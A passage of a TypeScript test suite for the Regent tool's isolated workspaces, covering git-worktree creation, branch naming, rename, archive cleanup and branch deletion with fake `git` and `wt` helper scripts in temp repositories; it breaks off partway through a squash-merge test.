/**
 * Isolated workspaces (#53), driven over the daemon socket as the CLI and the adapters drive them,
 * with real git in temp repos: the git-worktree provider (single and multi-repo, branch
 * collisions), the command provider (the stdout path contract, verification, failure, timeout,
 * and rollback), the wt preset against a fake `wt`, per-repo `.regent.toml`, archive cleanup
 * verdicts, `regent workspace rm`, and a daemon restart mid-creation.
 */
// @effect-diagnostics nodeBuiltinImport:off -- Tests write scripts and inspect real git checkouts.
import * as NodeChildProcess from "node:child_process";
import * as NodeFS from "node:fs";
import * as NodePath from "node:path";
import { describe, expect, it } from "@effect/vitest";
import * as Clock from "effect/Clock";
import * as Effect from "effect/Effect";
import * as Exit from "effect/Exit";
import * as Fiber from "effect/Fiber";
import * as Scope from "effect/Scope";
import type { PayloadOf } from "../src/engine/Operation.ts";
import type { ThreadDelegate } from "../src/threads/operations.ts";
import { type DelegateFixture, gitIn, setupDelegate, single } from "./delegateFixture.ts";
import type { FakeProcess } from "./fakeDriver.ts";
import { makeCli } from "./cliInProcess.ts";
import { crashImage, rejected, tempStateDir } from "./harness.ts";
import { heldWorkspace } from "./heldWorkspace.ts";
import { waitOutsideDaemon } from "./realWait.ts";
import { claimHere } from "../src/attach/wrapper.ts";

const real = (path: string) => NodeFS.realpathSync(path);

/**
 * The user's delegate of one target in alpha, as the daemon's command answers it: these tests watch an
 * isolated workspace while it is still `creating`, which the delegate verb waits past.
 */
const startDelegate = (
  fixture: Pick<DelegateFixture["world"], "dispatch">,
  payload: Omit<PayloadOf<typeof ThreadDelegate>, "project">,
  parentId?: string,
) =>
  fixture
    .dispatch("thread.delegate", { project: "alpha", ...payload }, parentId)
    .pipe(Effect.map(single));
const TEST_PATH = process.env["PATH"] ?? "";

/** Field `key` of a tool reply's `key: value` lines. */
const field = (text: string, key: string) =>
  text
    .split("\n")
    .find((line) => line.startsWith(`${key}: `))
    ?.slice(key.length + 2);

const piParent = (fixture: DelegateFixture, name = "lead") =>
  Effect.gen(function* () {
    const thread = (yield* fixture.world.verbs.human.create({
      where: { project: "alpha" },
      name: name,
    })).thread;
    const process = yield* fixture.world.wake(fixture.world.pi, thread.id);
    const link = yield* fixture.world.linkOf(process);
    return { thread, process, link };
  });

const piTurn = (process: FakeProcess, text: string) =>
  Effect.gen(function* () {
    yield* process.startTurn;
    yield* process.endTurn("completed", text);
    yield* process.handled;
  });

/** The user's isolated delegate, once its workspace has settled. */
const delegateIsolated = (fixture: DelegateFixture, payload: Record<string, unknown> = {}) =>
  Effect.gen(function* () {
    const started = yield* startDelegate(fixture.world, {
      task: "Work in your own checkout.",
      isolation: "isolated",
      ...payload,
    });
    expect(started.status).toBe("started");
    const settled = yield* fixture.regent.settled(started.thread.id);
    return { started, settled };
  });

const branches = (repo: string) => gitIn(repo, "branch", "--format=%(refname:short)").split("\n");

const commitFile = (dir: string, name: string, content: string | Uint8Array) => {
  NodeFS.writeFileSync(NodePath.join(dir, name), content);
  gitIn(dir, "add", name);
  gitIn(dir, "commit", "-q", "-m", `edit ${name}`);
};

const squashMerge = (repo: string, branch: string) => {
  gitIn(repo, "merge", "-q", "--squash", branch);
  gitIn(repo, "commit", "-q", "-m", `squash ${branch}`);
};

/** Writes an executable script and returns its path. */
const script = (dir: string, name: string, body: string) => {
  const path = NodePath.join(dir, name);
  NodeFS.writeFileSync(path, `#!/bin/sh\n${body}\n`, { mode: 0o755 });
  return path;
};

/** The git first on the test's PATH, which a fake git runs for everything but `--version`. */
const REAL_GIT = NodeChildProcess.execFileSync("sh", ["-c", "command -v git"], {
  encoding: "utf8",
}).trim();

/** Puts a git on `bin` that reports `version` and runs the real git otherwise. */
const fakeGit = (bin: string, version: string) =>
  script(
    bin,
    "git",
    `if [ "$1" = --version ]; then echo "git version ${version}"; else exec "${REAL_GIT}" "$@"; fi`,
  );

/**
 * A fake wt on `bin`: logs its argv, and makes or removes the worktree at its own path template. As
 * wt does, it removes a worktree named by path, refuses a branch with no local worktree, and
 * deletes an unmerged branch only with `--force-delete`. `wt hook` logs the directory it ran in.
 */
const fakeWt = (bin: string) =>
  script(
    bin,
    "wt",
    [
      'echo "$@" >> "$(dirname "$0")/wt.log"',
      'if [ "$1" = hook ]; then pwd -P >> "$(dirname "$0")/wt.log"; exit 0; fi',
      "root=$(git rev-parse --show-toplevel)",
      'if [ "$1" = switch ] && [ "$2" = --create ]; then',
      '  branch="$3"; base="$5"',
      '  path="$(dirname "$root")/wt/$(basename "$root").$(echo "$branch" | tr / -)"',
      '  git worktree add -q -b "$branch" "$path" "$base" >&2 || exit 1',
      '  echo "✓ Created" >&2',
      '  printf \'{"action":"created","branch":"%s","path":"%s"}\\n\' "$branch" "$path"',
      'elif [ "$1" = switch ]; then',
      '  branch="$2"',
      '  path="$(dirname "$root")/wt/$(basename "$root").$(echo "$branch" | tr / -)"',
      '  git worktree add -q "$path" "$branch" >&2 || exit 1',
      '  echo "✓ Created" >&2',
      '  printf \'{"action":"created","branch":"%s","path":"%s"}\\n\' "$branch" "$path"',
      "else",
      '  case "$2" in',
      '    /*) path="$2"; branch=$(git -C "$path" symbolic-ref --short -q HEAD);;',
      '    *) branch="$2"',
      '       path=$(git worktree list --porcelain | awk -v b="refs/heads/$branch" \'/^worktree /{p=$2} $0=="branch " b {print p}\')',
      '       if [ -z "$path" ]; then echo "✗ No branch named $branch" >&2; exit 1; fi;;',
      "  esac",
      '  case "$*" in',
      '    *--force-delete*) git worktree remove --force "$path" || exit 1; [ -z "$branch" ] || git branch -D "$branch";;',
      '    *--force*) git worktree remove --force "$path" || exit 1;;',
      '    *) git worktree remove "$path" || exit 1;;',
      "  esac",
      "  # Like wt, it deletes a merged branch unless told to keep it.",
      '  case "$*" in *--no-delete-branch*) ;; *) [ -z "$branch" ] || git branch -d "$branch" >/dev/null 2>&1;; esac',
      "fi",
    ].join("\n"),
  );

describe("git-worktree", () => {
  it.effect(
    "an isolated delegate creates a sibling worktree on a new branch from the parent's HEAD, and the child runs there",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const parent = yield* piParent(fixture);
        const head = gitIn(fixture.alpha, "rev-parse", "HEAD");
        // Uncommitted edits in the parent's workspace stay out of the child's.
        NodeFS.writeFileSync(NodePath.join(fixture.alpha, "draft.txt"), "not committed\n");
        const reply = yield* parent.link.delegate({ task: "Fix it.", isolation: "isolated" });
        expect(reply.isError).toBe(false);
        const path = NodePath.join(real(NodePath.dirname(fixture.alpha)), "alpha.general-1");
        expect(field(reply.text, "workspace")).toBe(`${path} (isolated, branch general-1)`);
        expect(field(reply.text, "workspace_note")).toBe(
          `Its branch general-1 starts from your workspace's HEAD commit (${head.slice(0, 12)}). Uncommitted edits stay out of it.`,
        );
        expect(gitIn(path, "rev-parse", "--abbrev-ref", "HEAD")).toBe("general-1");
        expect(gitIn(path, "rev-parse", "HEAD")).toBe(head);
        expect(NodeFS.existsSync(NodePath.join(path, "draft.txt"))).toBe(false);

        const child = yield* fixture.regent.show("general-1");
        expect(child.workspace).toMatchObject({
          path,
          provider: "git-worktree",
          branch: "general-1",
          state: "ready",
        });
        const childProcess = yield* fixture.world.processOf(fixture.world.pi, child.id);
        expect(childProcess.prompts).toHaveLength(1);
        expect(childProcess.spec.cwd).toBe(path);
        expect(childProcess.prompts[0]).toContain("Fix it.");

        // A child of the isolated child starts from its workspace's HEAD, not the project's.
        const childLink = yield* fixture.world.linkOf(childProcess);
        NodeFS.writeFileSync(NodePath.join(path, "work.txt"), "done\n");
        gitIn(path, "add", ".");
        gitIn(path, "commit", "-q", "-m", "work");
        const grand = yield* childLink.delegate({ task: "Review.", isolation: "isolated" });
        expect(grand.isError).toBe(false);
        const grandPath = NodePath.join(real(NodePath.dirname(fixture.alpha)), "alpha.general-2");
        expect(gitIn(grandPath, "rev-parse", "HEAD")).toBe(gitIn(path, "rev-parse", "HEAD"));
      }).pipe(Effect.scoped),
  );

  it.effect(
    "a taken branch name gets a numeric suffix, and the user's delegate starts from the project's HEAD",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        gitIn(fixture.alpha, "branch", "impl");
        const { started, settled } = yield* delegateIsolated(fixture, { name: "impl" });
        expect(started.workspace).toMatchObject({
          isolation: "isolated",
          provider: "git-worktree",
          branch: "impl-2",
          state: "creating",
        });
        expect(started.workspace.note).toContain("the project's HEAD commit");
        // The Thread takes the suffixed name too, so its name and branch stay equal (#780).
        expect(started.thread.name).toBe("impl-2");
        expect(started.workspace.note).toContain(
          "Branch impl was taken, so the Thread is named impl-2, as its branch is.",
        );
        expect(settled).toMatchObject({ state: "ready", branch: "impl-2" });
        expect(settled.path).toBe(
          NodePath.join(real(NodePath.dirname(fixture.alpha)), "alpha.impl-2"),
        );
        expect(gitIn(settled.path, "rev-parse", "HEAD")).toBe(
          gitIn(fixture.alpha, "rev-parse", "HEAD"),
        );
      }).pipe(Effect.scoped),
  );

  it.effect(
    "a role whose isolation is isolated gets its own workspace through every entry point (#720)",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({
          git: true,
          roles: { griller: 'isolation = "isolated"\n' },
        });
        const sibling = (name: string) =>
          NodePath.join(real(NodePath.dirname(fixture.alpha)), `alpha.${name}`);
        const isolatedAt = (name: string) =>
          Effect.gen(function* () {
            const thread = yield* fixture.regent.show(name);
            expect(thread.cwd).toBe(sibling(name));
            expect(thread.workspace).toMatchObject({
              path: sibling(name),
              provider: "git-worktree",
              branch: name,
              state: "ready",
            });
          });
        const { run } = makeCli(fixture.world);
        const head = gitIn(fixture.alpha, "rev-parse", "HEAD").slice(0, 12);

        // `regent new --role`: the user's Thread, which reports the workspace it made.
        const made = yield* run(["new", "--project", "alpha", "--role", "griller"]);
        expect(made.stderr).toBe("");
        expect(made.stdout).toContain(
          `Workspace: ${sibling("griller-1")} (isolated, branch griller-1). Its branch griller-1 starts from the project's HEAD commit (${head}). Uncommitted edits stay out of it.\n`,
        );
        yield* isolatedAt("griller-1");

        // `regent delegate --role`.
        const delegated = yield* run([
          "delegate",
          "--project",
          "alpha",
          "--role",
          "griller",
          "Go.",
        ]);
        expect(delegated.stderr).toBe("");
        yield* isolatedAt("griller-2");

        // `regent_delegate`, with one target and as a batch.
        const parent = yield* piParent(fixture);
        const one = yield* parent.link.delegate({ task: "Go.", role: "griller" });
        expect(one.isError, one.text).toBe(false);
        yield* isolatedAt("griller-3");
        const many = yield* parent.link.delegate({
          targets: [
            { task: "One.", role: "griller" },
            { task: "Two.", role: "griller" },
          ],
        });
        expect(many.isError, many.text).toBe(false);
        yield* isolatedAt("griller-4");
        yield* isolatedAt("griller-5");

        // The user may ask for the shared checkout, and for an isolated workspace from any role.
        const shared = yield* run([
          "new",
          "--project",
          "alpha",
          "--role",
          "griller",
          "--isolation",
          "shared",
        ]);
        expect(shared.stdout).toContain(`Workspace: ${real(fixture.alpha)} (shared).\n`);
        expect((yield* fixture.regent.show("griller-6")).workspace.provider).toBe("shared");
        expect(
          (yield* run(["new", "--project", "alpha", "--name", "own", "--isolation", "isolated"]))
            .stderr,
        ).toBe("");
        yield* isolatedAt("own");
      }).pipe(Effect.scoped),
  );

  it.effect("a multi-repo project's workspace is one directory with a worktree of each repo", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: { repos: ["api", "web"] } });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      const path = NodePath.join(real(NodePath.dirname(fixture.alpha)), "alpha.impl");
      expect(settled).toMatchObject({ state: "ready", path });
      for (const repo of ["api", "web"]) {
        const checkout = NodePath.join(path, repo);
        expect(gitIn(checkout, "rev-parse", "--abbrev-ref", "HEAD")).toBe("impl");
        expect(gitIn(checkout, "rev-parse", "HEAD")).toBe(
          gitIn(NodePath.join(fixture.alpha, repo), "rev-parse", "HEAD"),
        );
      }
      // Archived clean and merged: each worktree and branch goes, and the directory with them.
      yield* fixture.world.regent.archive(settled.threadId);
      expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
      expect(NodeFS.existsSync(path)).toBe(false);
      for (const repo of ["api", "web"]) {
        expect(branches(NodePath.join(fixture.alpha, repo))).toEqual(["main"]);
      }
    }).pipe(Effect.scoped),
  );
});

describe("a Thread's name and its branch stay equal (#780)", () => {
  it.effect("regent new on a taken branch names the Thread as its suffixed branch", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({
        git: true,
        roles: { griller: 'isolation = "isolated"\n' },
      });
      gitIn(fixture.alpha, "branch", "fix");
      gitIn(fixture.alpha, "branch", "griller-1");
      const { run } = makeCli(fixture.world);
      const made = yield* run([
        "new",
        "--project",
        "alpha",
        "--name",
        "fix",
        "--isolation",
        "isolated",
      ]);
      expect(made.stderr).toBe("");
      expect(made.stdout).toContain("alpha:fix-2");
      expect(made.stdout).toContain("(isolated, branch fix-2)");
      expect((yield* fixture.regent.show("fix-2")).workspace.branch).toBe("fix-2");
      // A generated name moves to the next free counter, and skips a live Thread's name.
      yield* fixture.world.verbs.human.create({ where: { project: "alpha" }, name: "griller-2" });
      expect((yield* run(["new", "--project", "alpha", "--role", "griller"])).stderr).toBe("");
      expect((yield* fixture.regent.show("griller-3")).workspace.branch).toBe("griller-3");
    }).pipe(Effect.scoped),
  );

  it.effect("rename renames a branch Regent made in every repo, and archive then finds it", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: { repos: ["api", "web"] } });
      const { settled } = yield* delegateIsolated(fixture, { name: "fix" });
      const { run } = makeCli(fixture.world);
      const renamed = yield* run(["rename", "alpha:fix", "login"]);
      expect(renamed.stderr).toBe("");
      expect(renamed.stdout).toContain("Its branch fix is now login, in each repo.");
      yield* fixture.world.drain();
      for (const repo of ["api", "web"]) {
        expect(branches(NodePath.join(fixture.alpha, repo))).toEqual(["login", "main"]);
        expect(gitIn(NodePath.join(settled.path, repo), "branch", "--show-current")).toBe("login");
      }
      const shown = yield* fixture.regent.show("login");
      expect(shown.workspace.branch).toBe("login");
      expect((yield* run(["show", "alpha:login"])).stdout).not.toContain("Branch ");

      // Merged in api only: archive keeps it for branch login, and workspace rm deletes that
      // branch where it is merged.
      commitFile(NodePath.join(settled.path, "web"), "feature.txt", "feature\n");
      yield* fixture.world.regent.archive(settled.threadId);
      const kept = yield* fixture.regent.settled(settled.threadId);
      expect(kept.reason).toContain("its branch login is neither merged nor pushed");
      yield* fixture.regent.removeWorkspace(settled.threadId);
      expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("removed");
      expect(branches(NodePath.join(fixture.alpha, "api"))).toEqual(["main"]);
      expect(branches(NodePath.join(fixture.alpha, "web"))).toContain("login");
    }).pipe(Effect.scoped),
  );

  it.effect("rename keeps a pushed or adopted branch, says so, and show lists it", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const remote = NodePath.join(NodePath.dirname(fixture.alpha), "remote.git");
      gitIn(NodePath.dirname(fixture.alpha), "init", "-q", "--bare", remote);
      gitIn(fixture.alpha, "remote", "add", "origin", remote);
      const pushed = yield* delegateIsolated(fixture, { name: "fix" });
      gitIn(pushed.settled.path, "push", "-q", "-u", "origin", "fix");
      gitIn(fixture.alpha, "branch", "feat/x");
      yield* delegateIsolated(fixture, { name: "adopt", branch: "feat/x" });
      const { run } = makeCli(fixture.world);

      const kept = yield* run(["rename", "alpha:fix", "login"]);
      expect(kept.stderr).toBe("");
      expect(kept.stdout).toContain(
        `It keeps branch fix, which tracks an upstream in ${real(fixture.alpha)}: rename that branch yourself.`,
      );
      const adopted = yield* run(["rename", "alpha:adopt", "other"]);
      expect(adopted.stdout).toContain("It keeps branch feat/x, which is not its name.");
      yield* fixture.world.drain();
      expect(branches(fixture.alpha)).toEqual(["feat/x", "fix", "main"]);
      expect((yield* run(["show", "alpha:login"])).stdout).toContain("  Branch           fix\n");
      expect((yield* fixture.regent.show("other")).workspace.branch).toBe("feat/x");
    }).pipe(Effect.scoped),
  );

  it.effect("rename refuses a name taken as a branch, and --project names the address", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      yield* delegateIsolated(fixture, { name: "fix" });
      gitIn(fixture.alpha, "branch", "login");
      const { run } = makeCli(fixture.world);
      const taken = yield* run(["rename", "alpha:fix", "login"]);
      expect(taken.code).not.toBe(0);
      expect(taken.stderr).toContain(`Branch login already exists in ${real(fixture.alpha)}.`);
      expect((yield* fixture.regent.show("fix")).name).toBe("fix");

      const gone = yield* run(["rename", "--project", "alpha", "fix", "other"]);
      expect(gone.code).not.toBe(0);
      expect(gone.stderr).toContain("Address the Thread as alpha:fix.");
      const listed = yield* run(["list", "--descendants-of", "fix", "--project", "alpha"]);
      expect(listed.stderr).toContain("Address the Thread as alpha:fix.");
    }).pipe(Effect.scoped),
  );
});

describe("branch deletion", () => {
  it.effect(
    "workspace rm --force removes a dirty checkout and keeps its branch, merged or not (#752)",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const unmerged = yield* delegateIsolated(fixture, { name: "impl" });
        commitFile(unmerged.settled.path, "feature.txt", "feature\n");
        const merged = yield* delegateIsolated(fixture, { name: "done" });
        for (const { settled } of [unmerged, merged]) {
          NodeFS.writeFileSync(NodePath.join(settled.path, "scratch.txt"), "unsaved\n");
          yield* fixture.world.regent.archive(settled.threadId);
          expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("kept");
          yield* fixture.regent.removeWorkspace(settled.threadId, true);
          expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({
            state: "removed",
          });
          expect(NodeFS.existsSync(settled.path)).toBe(false);
        }
        expect(branches(fixture.alpha)).toEqual(["done", "impl", "main"]);
      }).pipe(Effect.scoped),
  );

  it.effect("each repo's branch is deleted or kept by its own merged state (#752)", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: { repos: ["api", "web"] } });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      commitFile(NodePath.join(settled.path, "web"), "feature.txt", "feature\n");

      yield* fixture.world.regent.archive(settled.threadId);
      expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("kept");
      yield* fixture.regent.removeWorkspace(settled.threadId);
      expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
      expect(NodeFS.existsSync(settled.path)).toBe(false);
      expect(branches(NodePath.join(fixture.alpha, "api"))).toEqual(["main"]);
      expect(branches(NodePath.join(fixture.alpha, "web"))).toEqual(["impl", "main"]);
    }).pipe(Effect.scoped),
  );

  it.effect("a --branch that is the workspace base never counts as merged into itself (#752)", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({
        git: true,
        project: '[workspace]\nbase = "develop"\n',
      });
      gitIn(fixture.alpha, "branch", "develop");
      const { settled } = yield* delegateIsolated(fixture, { name: "impl", branch: "develop" });
      commitFile(settled.path, "feature.txt", "feature\n");

      yield* fixture.world.regent.archive(settled.threadId);
      const kept = yield* fixture.regent.settled(settled.threadId);
      expect(kept.reason).toContain("its branch develop is neither merged nor pushed");
      yield* fixture.regent.removeWorkspace(settled.threadId);
      expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("removed");
      expect(branches(fixture.alpha)).toEqual(["develop", "main"]);
    }).pipe(Effect.scoped),
  );
});

describe("cleanup on archive", () => {
  it.effect("removes a clean, merged workspace and deletes its branch", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      NodeFS.writeFileSync(NodePath.join(settled.path, "feature.txt"), "feature\n");
      gitIn(settled.path, "add", ".");
      gitIn(settled.path, "commit", "-q", "-m", "feature");
      gitIn(fixture.alpha, "merge", "-q", "--ff-only", "impl");

      yield* fixture.world.regent.archive(settled.threadId);
      expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
      expect(NodeFS.existsSync(settled.path)).toBe(false);
      expect(branches(fixture.alpha)).toEqual(["main"]);
      const kept = (yield* fixture.world.regent.attention(true)).filter(
        (item) => item.kind === "workspace-kept",
      );
      expect(kept).toEqual([]);
    }).pipe(Effect.scoped),
  );

  it.effect(
    "keeps a dirty workspace with an attention item, and workspace rm --force removes it",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        NodeFS.writeFileSync(NodePath.join(settled.path, "scratch.txt"), "unsaved\n");

        yield* fixture.world.regent.archive(settled.threadId);
        const kept = yield* fixture.regent.settled(settled.threadId);
        expect(kept.state).toBe("kept");
        expect(kept.reason).toContain("uncommitted or untracked files");
        expect(kept.reason).toContain("scratch.txt");
        expect(NodeFS.existsSync(NodePath.join(settled.path, "scratch.txt"))).toBe(true);
        const items = (yield* fixture.world.regent.attention(true)).filter(
          (item) => item.kind === "workspace-kept",
        );
        expect(items).toHaveLength(1);
        expect(items[0]).toMatchObject({
          kind: "workspace-kept",
          threadId: settled.threadId,
          summary: kept.reason,
          resolvedAt: null,
        });
        yield* fixture.world.drain();
        expect(
          fixture.world.notifier.items.filter((item) => item.kind === "workspace-kept"),
        ).toHaveLength(1);
        // `regent list` keeps the Thread in sight, and says why, as `regent tui` does (#512).
        const { run } = makeCli(fixture.world);
        const listRow = (stdout: string) =>
          stdout.split("\n").find((line) => line.startsWith("impl "));
        expect(listRow((yield* run(["list", "--project", "alpha"])).stdout)).toMatch(
          /^impl\s+alpha\s+pi\s+archived · workspace kept\s/,
        );

        // Without --force, regent refuses the dirty checkout and it stays kept.
        yield* fixture.regent.removeWorkspace(settled.threadId);
        const refused = yield* fixture.regent.settled(settled.threadId);
        expect(refused.state).toBe("kept");
        expect(refused.reason).toContain("scratch.txt");

        yield* fixture.regent.removeWorkspace(settled.threadId, true);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({
          state: "removed",
        });
        expect(NodeFS.existsSync(settled.path)).toBe(false);
        expect(branches(fixture.alpha)).toEqual(["impl", "main"]);
        const [item] = (yield* fixture.world.regent.attention(true)).filter(
          (candidate) => candidate.kind === "workspace-kept",
        );
        expect(item!.resolvedAt).not.toBeNull();
        // The user's Request, which archiving failed, still waits on them.
        expect(listRow((yield* run(["list", "--project", "alpha"])).stdout)).toMatch(
          /^impl\s+alpha\s+pi\s+archived · needs you\s/,
        );
      }).pipe(Effect.scoped),
  );

  it.effect(
    "keeps a clean workspace whose branch is neither merged nor pushed; workspace rm removes it and keeps the branch",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        NodeFS.writeFileSync(NodePath.join(settled.path, "feature.txt"), "feature\n");
        gitIn(settled.path, "add", ".");
        gitIn(settled.path, "commit", "-q", "-m", "feature");

        yield* fixture.world.regent.archive(settled.threadId);
        const kept = yield* fixture.regent.settled(settled.threadId);
        expect(kept).toMatchObject({ state: "kept" });
        expect(kept.reason).toContain("its branch impl is neither merged nor pushed");

        yield* fixture.regent.removeWorkspace(settled.threadId);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({
          state: "removed",
        });
        expect(NodeFS.existsSync(settled.path)).toBe(false);
        expect(branches(fixture.alpha)).toEqual(["impl", "main"]);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "checks out an existing --branch, which removing keeps while unmerged and deletes once merged (#752)",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        gitIn(fixture.alpha, "branch", "existing");
        const { started, settled } = yield* delegateIsolated(fixture, {
          name: "impl",
          branch: "existing",
        });
        expect(settled).toMatchObject({ state: "ready", branch: "existing" });
        expect(started.workspace.note).toBe("It checks out the existing branch existing.");
        expect(gitIn(settled.path, "rev-parse", "--abbrev-ref", "HEAD")).toBe("existing");
        commitFile(settled.path, "feature.txt", "feature\n");

        // Unmerged: archive keeps it, and --force removes the checkout and keeps the branch.
        yield* fixture.world.regent.archive(settled.threadId);
        expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("kept");
        yield* fixture.regent.removeWorkspace(settled.threadId, true);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({
          state: "removed",
        });
        expect(NodeFS.existsSync(settled.path)).toBe(false);
        expect(branches(fixture.alpha)).toEqual(["existing", "main"]);

        // Merged: the next adopter's workspace goes with its branch, as a branch Regent made does.
        gitIn(fixture.alpha, "merge", "-q", "--ff-only", "existing");
        const again = yield* delegateIsolated(fixture, { name: "again", branch: "existing" });
        yield* fixture.world.regent.archive(again.settled.threadId);
        expect(yield* fixture.regent.settled(again.settled.threadId)).toMatchObject({
          state: "removed",
        });
        expect(branches(fixture.alpha)).toEqual(["main"]);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "regent new --branch adopts a worktree already on it, which archive removes once merged (#756)",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const mine = `${fixture.alpha}-mine`;
        gitIn(fixture.alpha, "worktree", "add", "-q", "-b", "feat", mine);
        const path = NodeFS.realpathSync(mine);
        commitFile(path, "feature.txt", "feature\n");
        const created = yield* fixture.world.dispatch("thread.create", {
          cwd: path,
          name: "impl",
          isolation: "isolated",
          branch: "feat",
        });
        expect(created.workspaceNote).toContain(`the existing worktree at ${path}`);
        expect(yield* fixture.regent.settled(created.id)).toMatchObject({
          state: "ready",
          path,
          branch: "feat",
        });
        const shown = yield* fixture.regent.show("impl");
        expect(shown.cwd).toBe(path);
        expect(shown.workspace).toMatchObject({ path, branch: "feat" });

        gitIn(fixture.alpha, "merge", "-q", "--ff-only", "feat");
        yield* fixture.world.regent.archive(created.id);
        expect(yield* fixture.regent.settled(created.id)).toMatchObject({ state: "removed" });
        expect(NodeFS.existsSync(path)).toBe(false);
        expect(branches(fixture.alpha)).toEqual(["main"]);
      }).pipe(Effect.scoped),
  );

  it.effect("refuses a shared regent new run from a linked worktree of the project (#756)", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const mine = `${fixture.alpha}-mine`;
      gitIn(fixture.alpha, "worktree", "add", "-q", "-b", "feat", mine);
      NodeFS.mkdirSync(NodePath.join(mine, "sub"));
      const path = NodeFS.realpathSync(mine);
      const refused = yield* rejected(
        fixture.world.dispatch("thread.create", { cwd: NodePath.join(mine, "sub"), name: "x" }),
      );
      expect(refused.error.message).toBe(
        `${path} is a worktree of project alpha, and a shared Thread would run in the project's root, ${NodeFS.realpathSync(fixture.alpha)}, not there. To run in this worktree, give --isolation isolated --branch feat. To run in the root, run regent new from there, or give --project alpha.`,
      );
      yield* fixture.world.drain();
      expect(yield* fixture.regent.list()).toEqual([]);
      // Naming the project chooses its root.
      const named = yield* fixture.world.dispatch("thread.create", {
        cwd: path,
        project: "alpha",
        name: "lead",
      });
      expect((yield* fixture.regent.show(named.id)).cwd).toBe(NodeFS.realpathSync(fixture.alpha));
    }).pipe(Effect.scoped),
  );

  it.effect(
    "refuses a shared regent new from a worktree without suggesting isolation where the project cannot isolate (#758)",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({
          git: true,
          project: 'workspace_provider = "shared"',
        });
        const mine = `${fixture.alpha}-mine`;
        gitIn(fixture.alpha, "worktree", "add", "-q", "-b", "feat", mine);
        const path = NodeFS.realpathSync(mine);
        const refused = yield* rejected(
          fixture.world.dispatch("thread.create", { cwd: path, name: "x" }),
        );
        expect(refused.error.message).toBe(
          `${path} is a worktree of project alpha, and a shared Thread would run in the project's root, ${NodeFS.realpathSync(fixture.alpha)}, not there. Project alpha uses workspace_provider = "shared", so no Thread can run in this worktree. To run in the root, run regent new from there, or give --project alpha.`,
        );
        yield* fixture.world.drain();
        expect(yield* fixture.regent.list()).toEqual([]);
      }).pipe(Effect.scoped),
  );

  it.effect("refuses --branch for a Thread with shared isolation (#750)", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const refused = yield* rejected(
        startDelegate(fixture.world, { task: "Go.", isolation: "shared", branch: "feat/x" }),
      );
      expect(refused.error.message).toContain("shared isolation works on its parent's branch");
      const bad = yield* rejected(
        startDelegate(fixture.world, { task: "Go.", isolation: "isolated", branch: "a:b" }),
      );
      expect(bad.error.message).toContain('"a:b" is not a valid branch name');
      expect(yield* fixture.regent.list()).toEqual([]);
    }).pipe(Effect.scoped),
  );

  it.effect("removes a clean workspace whose branch is pushed, and keeps the branch", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const remote = NodePath.join(yield* tempStateDir, "remote.git");
      gitIn(NodePath.dirname(remote), "init", "-q", "--bare", remote);
      gitIn(fixture.alpha, "remote", "add", "origin", remote);
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      NodeFS.writeFileSync(NodePath.join(settled.path, "feature.txt"), "feature\n");
      gitIn(settled.path, "add", ".");
      gitIn(settled.path, "commit", "-q", "-m", "feature");
      gitIn(settled.path, "push", "-q", "origin", "impl");

      yield* fixture.world.regent.archive(settled.threadId);
      expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
      expect(NodeFS.existsSync(settled.path)).toBe(false);
      expect(branches(fixture.alpha)).toEqual(["impl", "main"]);
    }).pipe(Effect.scoped),
  );

  it.effect(
    "removes a squash-merged workspace and deletes its branch, with its remote branch deleted and pruned",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const remote = NodePath.join(yield* tempStateDir, "remote.git");
        gitIn(NodePath.dirname(remote), "init", "-q", "--bare", remote);
        gitIn(fixture.alpha, "remote", "add", "origin", remote);
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        commitFile(settled.path, "feature.txt", "feature\n");
        commitFile(settled.path, "feature.txt", "feature, reviewed\n");
        gitIn(settled.path, "push", "-q", "origin", "impl");
        squashMerge(fixture.alpha, "impl");
